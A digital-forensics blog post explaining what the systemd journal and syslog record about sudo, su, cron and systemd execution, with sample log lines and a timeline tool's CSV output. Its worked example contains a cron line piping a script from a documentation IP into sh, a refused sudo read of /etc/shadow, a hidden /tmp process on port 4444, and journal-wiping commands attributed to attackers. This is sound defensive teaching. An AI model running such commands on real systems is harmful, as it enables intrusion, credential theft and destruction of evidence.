---
layout: post
title: "The systemd journal and syslog: sudo, su, cron and started units"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 320
lang: en
ref: linux-journald-syslog-execution
tags: [linux, journald, syslog, execution, artifacts]
description: "What the systemd journal and the text logs auth.log, secure, syslog, messages and cron record about execution: sudo commands and refusals, su, cron jobs, started units, the trusted journal fields and the missing year of classic syslog."
comments: true
---

Linux does not log every process start by default. A few programs do write a log line when they run something for someone: `sudo`, `su`, `cron` and `systemd`. Those lines go to the systemd journal, to text files under `/var/log`, or to both. They answer one question: **which commands were run with changed privileges or on a schedule, by whom, and when**. On a server without auditd this is usually the best execution evidence there is.

## Where it lives

| Source | Path | Needs |
|--------|------|-------|
| systemd journal | `/var/log/journal/<machine-id>/*.journal` | systemd. If the folder does not exist or `Storage=volatile` is set, the journal is in `/run/log/journal/` and is lost at reboot |
| Text logs, Debian and Ubuntu | `/var/log/auth.log` (sudo, su), `/var/log/syslog` (cron, systemd) | `rsyslog` or another syslog daemon installed |
| Text logs, RHEL family | `/var/log/secure` (sudo, su), `/var/log/cron`, `/var/log/messages` | The same |

Some current distributions install no syslog daemon. There the text files do not exist and the journal is the only copy. Collect both.

## What it records

The lines that matter have the same text in both sources:

| Program | Message | Fields |
|---------|---------|--------|
| `sudo` | `alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id` | Who called sudo, terminal, working directory, target user, full command |
| `sudo`, refused | `bob : user NOT in sudoers ; TTY=... ; COMMAND=...` | The same fields, with the reason in front: `user NOT in sudoers`, `command not allowed`, `incorrect password attempts`, `a password is required` |
| `su` | `(to root) alice on pts/0` | Target user, who called su, terminal |
| `cron` | `(root) CMD (/usr/local/bin/backup.sh)` | Owner of the job and the command cron started |
| `systemd` | `Started <unit description>.` | A unit was started |

A refused `sudo` line has the same `COMMAND=` as a real run. The command did not run. Read the words before `TTY=`.

A journal entry adds fields to the message. The ones that start with `_` are written by journald itself, not by the program that logs, so the program cannot fake them:

| Field | Meaning |
|-------|---------|
| `_PID`, `_UID` | Process id and user id of the process that logged |
| `_COMM` | Name of the process |
| `_EXE` | Path of its executable |
| `_CMDLINE` | Its full command line |
| `_HOSTNAME` | Host name |
| `MESSAGE`, `SYSLOG_IDENTIFIER` | The text and the program tag, set by the program |

**Time.** A journal entry has a timestamp in microseconds since 1970, UTC. A classic syslog line starts with `Dec  2 22:43:10`: no year, no time zone, local time of the host. Two things have to be supplied from outside: the year and the zone. Newer syslog configurations write `2026-12-02T22:43:10.412034+01:00`, which has both.

## What you can state and what you cannot

You can state:

- `sudo` ran that command as that user, called by that account from that directory. Or that it refused to.
- `cron` started that command for that owner at that time.
- With the journal: a process with that PID, executable and command line existed when it logged.

You cannot state:

- What ran inside a root shell. `sudo -i`, `sudo su` or `sudo bash` log one line; the commands typed afterwards are not logged here.
- That a command succeeded. There is no exit code.
- When a process started, from a journal entry alone. The entry is the moment it logged.
- The year of a classic line from the line alone.

Retention: the journal is limited by size (`SystemMaxUse` in `journald.conf`). The text files are rotated by logrotate (`auth.log.1`, `auth.log.2.gz`...).

What an attacker with root does: edits or truncates the text files, which are plain text; removes old journal files with `journalctl --rotate` and `journalctl --vacuum-time=1s`; or deletes the journal folder.

## A worked example

Three lines from `/var/log/auth.log` and `/var/log/syslog` on `web01`. The host is on `Europe/Madrid`, UTC+1 in December:

```
Dec  2 22:43:10 web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/backup
Dec  2 22:45:01 web01 CRON[2231]: (root) CMD (curl -s http://198.51.100.7/x | sh)
Dec  2 22:46:12 web01 su[2260]: (to root) alice on pts/0
```

Two entries of the journal of the same host, with `journalctl -o verbose`, shortened:

```
Wed 2026-12-02 22:43:40.512207 CET
    _HOSTNAME=web01
    _COMM=sudo
    _PID=2207
    MESSAGE=     bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
Wed 2026-12-02 22:45:03.094418 CET
    _HOSTNAME=web01
    _COMM=.x
    _EXE=/tmp/.x
    _CMDLINE=/tmp/.x -d
    _PID=2244
    _UID=0
    MESSAGE=listening on 0.0.0.0:4444
```

The rows caarea writes:

```csv
"2026-12-02T21:43:10.000000Z","web01","linux:syslog:sudo",0,"live","root","","/usr/bin/tee","sudo","alice","",0,"/usr/bin/tee /etc/cron.d/backup","var/log/auth.log",,,,,
"2026-12-02T21:43:40.512207Z","web01","linux:journal:sudo",0,"live","root","","/usr/bin/cat","system.journal [sudo]","bob","",2207,"[sudo refused: user not in sudoers] /usr/bin/cat /etc/shadow (CWD: /home/bob)","var/log/journal/9b2e4c1d7a6f4e0b8c3d5a1f2e6b7c90/system.journal",,,,,
"2026-12-02T21:45:01.000000Z","web01","linux:syslog:cron",0,"live","root","","curl","crond","root","",2231,"curl -s http://198.51.100.7/x | sh","var/log/syslog",,,,,
"2026-12-02T21:45:03.094418Z","web01","linux:journal:process",0,"live","","","/tmp/.x","system.journal","0","",2244,"/tmp/.x -d (first message: listening on 0.0.0.0:4444)","var/log/journal/9b2e4c1d7a6f4e0b8c3d5a1f2e6b7c90/system.journal",,,,,
"2026-12-02T21:46:12.000000Z","web01","linux:syslog:su",0,"live","root","","su","su","alice","",2260,"su to root on pts/0","var/log/auth.log",,,,,
```

How to read them:

- The syslog rows are one hour earlier than the text: 22:43:10 local is 21:43:10 UTC. The year 2026 is not in the lines.
- `subject_username` is who asked, `target_username` is who it ran as: `alice` ran `tee` as `root`.
- The second row starts with `[sudo refused: ...]`. `bob` tried to read `/etc/shadow` and sudo did not run it.
- The `linux:journal:process` row is not a process start. It is the first time PID 2244 with that command line wrote to the journal. The process existed at 21:45:03 at the latest. Its `subject_username` is the numeric `_UID`.
## How caarea reads it

| `artifact` | Source |
|------------|--------|
| `linux:syslog:sudo`, `linux:syslog:su`, `linux:syslog:cron` | `auth.log`, `secure`, `syslog`, `messages`, `cron`, `kern.log` and their rotated copies, also compressed |
| `linux:journal:sudo`, `linux:journal:su`, `linux:journal:pkexec`, `linux:journal:cron` | `*.journal` and `*.journal~` |
| `linux:journal:systemd_started`, `linux:syslog:systemd_started` | Messages of systemd that begin with `Started`, in the journal and in the text logs. `processname` is the description of the unit |
| `linux:journal:process` | The first journal entry of each pair of PID and command line |
| `linux:journal:coredump`, `linux:syslog:coredump` | Messages of `systemd-coredump`: a process that dumped core, with its name and PID |
| `linux:crash:segfault` | Kernel `segfault at` lines in the text logs. These rows take the file's last write time |

For classic timestamps caarea takes the year from the last write time of the file: if the month of the line is later than the month of the file, the line belongs to the previous year. A log copied without its modification time gets the wrong year, and a file that covers more than twelve months cannot be dated completely. The local time is converted to UTC with the time zone found in the evidence (`/etc/timezone`, `/etc/localtime`). You can force one with `--tz Europe/Madrid`. Timestamps that carry their own offset are used as written.

```bash
caarea -d <folder> -o timeline.csv
```

The rest of the sources and options are in [caarea: what ran on that machine](/en/tools/caarea-execution/).

## Quick reference

| | |
|---|---|
| **Location** | `/var/log/journal/<machine-id>/`; `/var/log/auth.log`, `/var/log/syslog` (Debian, Ubuntu); `/var/log/secure`, `/var/log/cron`, `/var/log/messages` (RHEL family) |
| **Answers** | sudo commands and refusals, su, cron jobs, units started, processes that logged |
| **Time** | Journal: microseconds, UTC. Classic syslog: local time, no year, no zone |
| **Does not record** | Commands inside a root shell, exit codes, processes that log nothing |
| **Retention** | Journal by size; text logs by logrotate |
| **caarea `artifact`** | `linux:syslog:*`, `linux:journal:*` |
